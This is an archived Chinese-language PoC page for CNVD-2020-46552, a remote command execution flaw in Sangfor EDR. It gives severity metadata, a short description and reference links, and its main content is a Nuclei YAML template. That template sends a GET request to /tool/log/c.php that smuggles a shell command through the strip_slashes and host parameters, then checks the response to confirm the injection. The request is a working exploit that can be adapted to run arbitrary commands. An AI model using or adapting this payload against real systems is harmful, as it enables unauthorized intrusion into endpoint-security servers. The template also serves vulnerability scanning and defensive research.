---
title: 'CNVD-2020-46552: Sangfor EDR - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: Sangfor EDR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-46552.yaml
biupoc_url: https://poc.biu.life/ti/n9gJ52oM8Z4Ga7ZjZa8ry9DGZHzDzErwH5keK9qLcnaELYcG7yEC1MpDN2n5g4eBY05Cf87R0HYfFTgI8m1UCbqEztrS_QI2mTrYCw
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-46552
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2020-46552.yaml
- https://s4e.io/tools/sangfor-edr-remote-code-execution-cnvd-2020-46552
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34041
- http://www.ol4three.com/2020/09/13/WEB/Exploit/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8Dedr%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://www.modb.pro/db/144475
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://stack.chaitin.com/poc/detail/3206
---

# CNVD-2020-46552: Sangfor EDR - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n9gJ52oM8Z4Ga7ZjZa8ry9DGZHzDzErwH5keK9qLcnaELYcG7yEC1MpDN2n5g4eBY05Cf87R0HYfFTgI8m1UCbqEztrS_QI2mTrYCw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor EDR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor Endpoint Monitoring and Response Platform (EDR) contains a remote code execution vulnerability. An attacker could exploit this vulnerability by constructing an HTTP request which could execute arbitrary commands on the target host.

## PoC

```yaml
id: CNVD-2020-46552

info:
  name: Sangfor EDR - Remote Code Execution
  author: ritikchaddha
  severity: critical
  description: Sangfor Endpoint Monitoring and Response Platform (EDR) contains a remote code execution vulnerability. An attacker could exploit this vulnerability by constructing an HTTP request which could execute arbitrary commands on the target host.
  reference:
    - https://www.modb.pro/db/144475
    - https://blog.csdn.net/bigblue00/article/details/108434009
    - https://cn-sec.com/archives/721509.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: cnvd,cnvd2020,sangfor,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tool/log/c.php?strip_slashes=printf&host=nl+c.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "$show_input = function($info)")'
          - 'contains(body, "$strip_slashes($host)")'
          - 'contains(body, "Log Helper")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100fa3e1466f1917407d550cca9f8f2d3366b96cd15b4fb4cd8124bfa4afefec00d02210080f178b41c0b17d8d71e12a0e9dd53c2ad215808f47ba0b108c51bfa78c07051:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-46552-sangfor-edr-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2020-46552-sangfor-edr-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-46552.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-46552
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2020-46552.yaml
- https://s4e.io/tools/sangfor-edr-remote-code-execution-cnvd-2020-46552
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34041
- http://www.ol4three.com/2020/09/13/WEB/Exploit/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8Dedr%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://www.modb.pro/db/144475
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://stack.chaitin.com/poc/detail/3206
